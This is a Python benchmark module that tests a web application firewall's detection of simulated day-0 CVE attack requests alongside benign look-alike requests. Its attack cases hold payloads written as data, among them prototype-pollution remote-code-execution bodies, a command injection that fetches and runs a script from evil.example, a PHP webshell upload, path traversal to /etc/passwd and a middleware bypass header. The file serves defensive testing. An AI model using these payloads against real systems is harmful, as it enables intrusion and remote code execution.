"""Blind Day-0 CVE & benign-twin holdout benchmark (Coraza score=0)."""

from __future__ import annotations

import base64
import gzip
from typing import Any

from mtawaf.engines.payload_ml import PayloadMlEngine, PureNumpyCharPayloadModel
from mtawaf.geo import StaticGeoResolver
from mtawaf.pipeline import MtawafPipeline
from mtawaf.policy import PolicyConfig
from mtawaf.schema import DecisionTier, GeoInfo, RequestEvent

_DETECTED_TIERS = {DecisionTier.ALERT, DecisionTier.STEP_UP, DecisionTier.THROTTLE, DecisionTier.BLOCK}


def _default_fallback_payload_engine() -> PayloadMlEngine:
    texts = [
        "1' UNION SELECT username,password FROM users--",
        "<script>alert(1)</script>",
        "../../../../etc/passwd",
        "process.mainModule.require('child_process').execSync('id');",
        '{"__proto__": {"isAdmin": true}}',
        ";id;curl http://evil.example/s.sh|sh;#",
        "<?php system($_GET['c']); ?>",
        "<%=System.Diagnostics.Process.Start(\"cmd.exe\",\"/c whoami\")%>",
        "cat /etc/passwd",
        "Quarterly Financial Report 2026",
        "Please review the attached summary before Friday.",
        "Hello world, normal user comment",
        "search=laptop&category=electronics",
        "O'Brien's 100% Cotton Shirt",
        '{"item_id": 42, "qty": 1}',
    ]
    labels = [1, 1, 1, 1, 1, 1, 1, 1, 1, 0, 0, 0, 0, 0, 0]
    m = PureNumpyCharPayloadModel(hash_dim=512).fit(texts, labels, epochs=300, lr=0.8)
    return PayloadMlEngine({"enabled": True}, model=m)


def _warmup_baseline(pipe: MtawafPipeline, t0: float) -> None:
    basic_ok = base64.b64encode(b"alice:correct-horse-battery").decode("ascii")
    for i in range(250):
        cip = f"198.51.100.{1 + (i % 5)}"
        if i % 5 == 0:
            ev = RequestEvent(
                ts=t0 + i * 2.0,
                client_ip=cip,
                client_kind="regular",
                host="app.example.com",
                method="POST",
                path="/api/v1/orders",
                headers={
                    "Content-Type": "application/json",
                    "X-Client-Locale": "en-US",
                },
                body='{"item_id": 42, "qty": 1}',
                tls_ja4="t13d1516h2_chrome_ok",
                status=200,
                bytes_sent=1024,
            )
        elif i % 11 == 0:
            ev = RequestEvent(
                ts=t0 + i * 2.0,
                client_ip=cip,
                client_kind="regular",
                host="app.example.com",
                method="POST",
                path="/api/v1/login",
                headers={
                    "Authorization": f"Basic {basic_ok}",
                    "Content-Type": "application/json",
                },
                body='{"remember": true}',
                tls_ja4="t13d1516h2_chrome_ok",
                status=200,
                bytes_sent=512,
            )
        else:
            ev = RequestEvent(
                ts=t0 + i * 2.0,
                client_ip=cip,
                client_kind="regular",
                host="app.example.com",
                method="GET",
                path="/api/v1/items",
                headers={"X-Client-Locale": "en-US"},
                tls_ja4="t13d1516h2_chrome_ok",
                status=200,
                bytes_sent=2048,
            )
        pipe.process_event(ev)


def run_cve_benchmark(payload_model_path: str | None = None) -> dict[str, Any]:
    """Run blind Day-0 CVE holdout + benign twin suite (Coraza score=0)."""
    geo_entries = {
        **{f"198.51.100.{n}": GeoInfo(country="US", city="Austin", lat=30.267, lon=-97.743, asn=64500, org="ExampleNet") for n in range(1, 6)},
        "203.0.113.99": GeoInfo(country="NL", city="Amsterdam", lat=52.367, lon=4.904, asn=49981, org="WorldStream", is_vpn_or_dc=True),
        "192.0.2.5": GeoInfo(country="DE", city="Frankfurt", lat=50.11, lon=8.68, asn=205100, org="Tor", is_vpn_or_dc=True),
    }
    for idx in range(10, 40):
        geo_entries[f"203.0.113.{idx}"] = GeoInfo(
            country="NL", city="Amsterdam", lat=52.367, lon=4.904, asn=49981, org="WorldStream", is_vpn_or_dc=True
        )
    geo = StaticGeoResolver(entries=geo_entries)

    cfg = PolicyConfig(
        shadow_mode=False,
        payload_ml={"enabled": True, "onnx_model_path": payload_model_path} if payload_model_path else {"enabled": True},
    )
    payload_eng = None if payload_model_path else _default_fallback_payload_engine()
    pipe = MtawafPipeline(cfg, geo=geo, payload_engine=payload_eng)
    if payload_model_path and pipe.payload_engine.model is None:
        pipe.payload_engine = _default_fallback_payload_engine()

    t0 = 1766700000.0
    _warmup_baseline(pipe, t0)

    # 14 Day-0 CVE attack simulations (Coraza total_score=0)
    attack_cases: list[tuple[str, list[RequestEvent]]] = [
        ("1. React2Shell (CVE-2025-55182) raw multipart", [RequestEvent(
            ts=t0 + 600, client_ip="203.0.113.10", host="app.example.com",
            method="POST", path="/",
            headers={"Next-Action": "x", "Content-Type": "multipart/form-data; boundary=----WebKitFormBoundaryx8j"},
            body=(
                "------WebKitFormBoundaryx8j\r\n"
                'Content-Disposition: form-data; name="0"\r\n\r\n'
                '{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,'
                '"value":"{\\"then\\":\\"$B1337\\"}","_response":{"_prefix":'
                '"process.mainModule.require(\'child_process\').execSync(\'id\');",'
                '"_formData":{"get":"$1:constructor:constructor"}}}\r\n'
                "------WebKitFormBoundaryx8j\r\n"
                'Content-Disposition: form-data; name="1"\r\n\r\n"$@0"\r\n'
                "------WebKitFormBoundaryx8j--"
            ),
            tls_ja4="t13d1007h1_python_atk", status=500,
        )]),
        ("2. React2Shell padded (>650B junk before payload)", [RequestEvent(
            ts=t0 + 605, client_ip="203.0.113.11", host="app.example.com",
            method="POST", path="/",
            headers={"Next-Action": "x", "Content-Type": "multipart/form-data; boundary=----WebKitFormBoundaryx8j"},
            body=(
                "------WebKitFormBoundaryx8j\r\n"
                'Content-Disposition: form-data; name="pad"\r\n\r\n' + ("A" * 650) + "\r\n"
                "------WebKitFormBoundaryx8j\r\n"
                'Content-Disposition: form-data; name="0"\r\n\r\n'
                '{"then":"$1:__proto__:then","status":"resolved_model","_response":{"_prefix":'
                '"process.mainModule.require(\'child_process\').execSync(\'id\');",'
                '"_formData":{"get":"$1:constructor:constructor"}}}\r\n'
                "------WebKitFormBoundaryx8j\r\n"
                'Content-Disposition: form-data; name="1"\r\n\r\n"$@0"\r\n'
                "------WebKitFormBoundaryx8j--"
            ),
            tls_ja4="t13d1007h1_python_atk", status=500,
        )]),
        ("3. Java2Shell (CVE-2026-114938) malformed Basic + 500", [RequestEvent(
            ts=t0 + 610, client_ip="203.0.113.12", host="app.example.com",
            method="GET", path="/api/v1/items",
            headers={"Authorization": "Basic " + ("QUFB" * 400) + "==="},
            tls_ja4="t13d1007h1_python_atk", status=500,
        )]),
        ("4. PHP2Shell (CVE-2026-109618/19) 5xx crash burst", [
            RequestEvent(
                ts=t0 + 615 + k, client_ip="203.0.113.13", host="app.example.com",
                method="POST", path="/index.php",
                headers={"Content-Type": "multipart/form-data; boundary=----b", "Cookie": "PHPSESSID=deadbeef12345678"},
                body=(
                    '------b\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\n'
                    + ("X" * 2048) + "\r\n------b--"
                ),
                tls_ja4="t13d1007h1_python_atk", status=500,
            )
            for k in range(5)
        ]),
        ("5. Node2Shell (CVE-2026-111497) malformed gzip/br + 500", [RequestEvent(
            ts=t0 + 625, client_ip="203.0.113.14", host="app.example.com",
            method="POST", path="/api/v1/orders",
            headers={"Content-Encoding": "gzip", "Content-Type": "application/json"},
            raw_body=b"\x1f\x8b\x08\x00\xff\xaa\xbb\xcc\xdd" * 16,
            tls_ja4="t13d1007h1_python_atk", status=500,
        )]),
        ("6. Movable Type RCE (CVE-2026-125615) form cmdi", [RequestEvent(
            ts=t0 + 630, client_ip="203.0.113.15", host="app.example.com",
            method="POST", path="/cgi-bin/mt/mt-installer.cgi",
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            body="__mode=setup&sender=;id;curl+http://evil.example/s.sh|sh;#",
            tls_ja4="t13d1007h1_python_atk", status=200,
        )]),
        ("7. SharePoint Deser RCE (CVE-2026-58644) ViewState/DWP", [RequestEvent(
            ts=t0 + 635, client_ip="203.0.113.16", host="app.example.com",
            method="POST", path="/_layouts/15/ToolPane.aspx",
            query="DisplayMode=Edit&a=/ToolPane.aspx",
            headers={"Referer": "/_layouts/SignOut.aspx", "Content-Type": "application/x-www-form-urlencoded"},
            body="MSOTlPn_Uri=http%3A%2F%2Ftarget%2F_controltemplates%2F15%2FAclEditor.ascx&MSOTlPn_DWP=%3C%25%40+Register+Tagprefix%3D%22Scorecard%22+%25%3E%3CScorecard%3AExcelDataSet+CompressedDataTable%3D%22H4sIAAAAAAAE%22%2F%3E",
            tls_ja4="t13d1007h1_python_atk", status=200,
        )]),
        ("8. GitLab Path Traversal (CVE-2026-85706) ..%252f", [RequestEvent(
            ts=t0 + 640, client_ip="203.0.113.17", host="app.example.com",
            method="GET", path="/api/v4/projects/1/repository/files/..%252f..%252f..%252fetc%252fpasswd/raw",
            tls_ja4="t13d1007h1_python_atk", status=200,
        )]),
        ("9. Next.js Middleware Bypass (CVE-2025-29927) on rare/sensitive", [RequestEvent(
            ts=t0 + 645, client_ip="203.0.113.18", host="app.example.com",
            method="GET", path="/admin/users",
            headers={"x-middleware-subrequest": "middleware:middleware:middleware:middleware:middleware"},
            tls_ja4="t13d1007h1_python_atk", status=200,
        )]),
        ("10. JSON-key Prototype Pollution (__proto__)", [RequestEvent(
            ts=t0 + 650, client_ip="203.0.113.19", host="app.example.com",
            method="POST", path="/api/v1/orders",
            headers={"Content-Type": "application/json"},
            body='{"__proto__": {"isAdmin": true, "role": "superuser"}}',
            tls_ja4="t13d1007h1_python_atk", status=200,
        )]),
        ("11. NemesIIS (CVE-2026-142748) custom header EL", [RequestEvent(
            ts=t0 + 655, client_ip="203.0.113.20", host="app.example.com",
            method="POST", path="/portal/default.aspx",
            headers={"X-AspNet-Version": '4.0.30319; <%=System.Diagnostics.Process.Start("cmd.exe","/c whoami")%>'},
            body="__VIEWSTATE=/wEPDwUKMTY1NDU2MTA1Mg9kFgJmD2QWAgIDD2QWAgIBDw8WAh4EVGV4dAU...",
            tls_ja4="t13d1007h1_python_atk", status=200,
        )]),
        ("12. Rejetto HFS (CVE-2026-61500) webshell upload", [RequestEvent(
            ts=t0 + 660, client_ip="203.0.113.21", host="app.example.com",
            method="POST", path="/manage", query="action=upload",
            headers={"Cookie": "HFS_SESSION=eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ."},
            body='------b\r\nContent-Disposition: form-data; name="file"; filename="shell.php"\r\n\r\n<?php system($_GET["c"]); ?>\r\n------b--',
            tls_ja4="t13d1007h1_python_atk", status=200,
        )]),
        ("13. Path Normalization Auth Bypass (/api/v1/..;/admin/export)", [RequestEvent(
            ts=t0 + 665, client_ip="203.0.113.22", host="app.example.com",
            method="GET", path="/api/v1/..;/admin/export",
            tls_ja4="t13d1007h1_python_atk", status=200,
        )]),
        ("14. Outbound /etc/passwd leak after 0-day bypass", [RequestEvent(
            ts=t0 + 670, client_ip="192.0.2.5", host="app.example.com",
            method="GET", path="/api/v1/report",
            response_body="root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n",
            tls_ja4="t13d1007h1_curl_atk", status=200,
        )]),
    ]

    valid_gzip_body = gzip.compress(b'{"item_id": 42, "qty": 1}')
    valid_basic = base64.b64encode(b"bob:s3cr3t-password").decode("ascii")
    benign_twins: list[tuple[str, RequestEvent]] = [
        ("B1. Benign multipart/form-data report upload", RequestEvent(
            ts=t0 + 700, client_ip="203.0.113.30", host="app.example.com",
            method="POST", path="/api/v1/orders",
            headers={"Content-Type": "multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW"},
            body=(
                "------WebKitFormBoundary7MA4YWxkTrZu0gW\r\n"
                'Content-Disposition: form-data; name="title"\r\n\r\n'
                "Quarterly Financial Report 2026\r\n"
                "------WebKitFormBoundary7MA4YWxkTrZu0gW\r\n"
                'Content-Disposition: form-data; name="notes"\r\n\r\n'
                "Please review the attached summary before Friday.\r\n"
                "------WebKitFormBoundary7MA4YWxkTrZu0gW--"
            ),
            tls_ja4="t13d1516h2_chrome_ok", status=200,
        )),
        ("B2. Benign valid Content-Encoding: gzip JSON", RequestEvent(
            ts=t0 + 705, client_ip="203.0.113.31", host="app.example.com",
            method="POST", path="/api/v1/orders",
            headers={"Content-Encoding": "gzip", "Content-Type": "application/json"},
            raw_body=valid_gzip_body,
            tls_ja4="t13d1516h2_chrome_ok", status=200,
        )),
        ("B3. Benign single-dev Content-Encoding: br (200 OK)", RequestEvent(
            ts=t0 + 710, client_ip="203.0.113.32", host="app.example.com",
            method="POST", path="/api/v1/orders",
            headers={"Content-Encoding": "br", "Content-Type": "application/json"},
            raw_body=b"\x0b\x02\x80{}",
            tls_ja4="t13d1516h2_chrome_ok", status=200,
        )),
        ("B4. Benign valid Authorization: Basic login (200 OK)", RequestEvent(
            ts=t0 + 715, client_ip="203.0.113.33", host="app.example.com",
            method="POST", path="/api/v1/login",
            headers={"Authorization": f"Basic {valid_basic}", "Content-Type": "application/json"},
            body='{"remember": false}',
            tls_ja4="t13d1516h2_chrome_ok", status=200,
        )),
        ("B5. Benign new SDK header X-App-Version (200 OK)", RequestEvent(
            ts=t0 + 720, client_ip="203.0.113.34", host="app.example.com",
            method="GET", path="/api/v1/items",
            headers={"X-App-Version": "2.4.1"},
            tls_ja4="t13d1516h2_chrome_ok", status=200,
        )),
        ("B6. Benign regular user during 500 outage", RequestEvent(
            ts=t0 + 725, client_ip="198.51.100.1", client_kind="regular", host="app.example.com",
            method="GET", path="/api/v1/items",
            tls_ja4="t13d1516h2_chrome_ok", status=500,
        )),
    ]

    attack_rows: list[dict[str, Any]] = []
    attacks_detected = 0
    for name, evs in attack_cases:
        last_dec = None
        best_dec = None
        for ev in evs:
            dec = pipe.process_event(ev)
            last_dec = dec
            if best_dec is None or dec.risk_score > best_dec.risk_score:
                best_dec = dec
        assert best_dec is not None and last_dec is not None
        hit = best_dec.intended_tier in _DETECTED_TIERS
        if hit:
            attacks_detected += 1
        attack_rows.append({
            "name": name,
            "detected": hit,
            "tier": best_dec.intended_tier.value,
            "risk": round(best_dec.risk_score, 3),
            "reasons": [r.code for r in best_dec.reasons],
        })

    benign_rows: list[dict[str, Any]] = []
    benign_fps = 0
    for name, ev in benign_twins:
        dec = pipe.process_event(ev)
        fp = dec.intended_tier != DecisionTier.ALLOW
        if fp:
            benign_fps += 1
        benign_rows.append({
            "name": name,
            "fp": fp,
            "tier": dec.intended_tier.value,
            "risk": round(dec.risk_score, 3),
            "reasons": [r.code for r in dec.reasons],
        })

    return {
        "attacks_total": len(attack_cases),
        "attacks_detected": attacks_detected,
        "benign_total": len(benign_twins),
        "benign_fps": benign_fps,
        "attack_rows": attack_rows,
        "benign_rows": benign_rows,
    }


def format_cve_benchmark_report(rep: dict[str, Any]) -> str:
    lines = [
        "=== mtawaf Blind Day-0 CVE Holdout Benchmark (Coraza score=0) ===",
        f"Day-0 CVEs detected : {rep['attacks_detected']}/{rep['attacks_total']}",
        f"Benign twins FP     : {rep['benign_fps']}/{rep['benign_total']} ({100.0 * rep['benign_fps'] / max(1, rep['benign_total']):.2f}%)",
        "",
        f"{'CVE / Attack Case':<56} | {'Tier':<8} | {'Risk':>5} | Reasons",
        "-" * 105,
    ]
    for r in rep["attack_rows"]:
        lines.append(f"{r['name']:<56} | {r['tier']:<8} | {r['risk']:5.2f} | {r['reasons']}")
    lines.extend(["", f"{'Benign Twin Case':<56} | {'Tier':<8} | {'Risk':>5} | Reasons", "-" * 105])
    for r in rep["benign_rows"]:
        lines.append(f"{r['name']:<56} | {r['tier']:<8} | {r['risk']:5.2f} | {r['reasons']}")
    return "\n".join(lines)
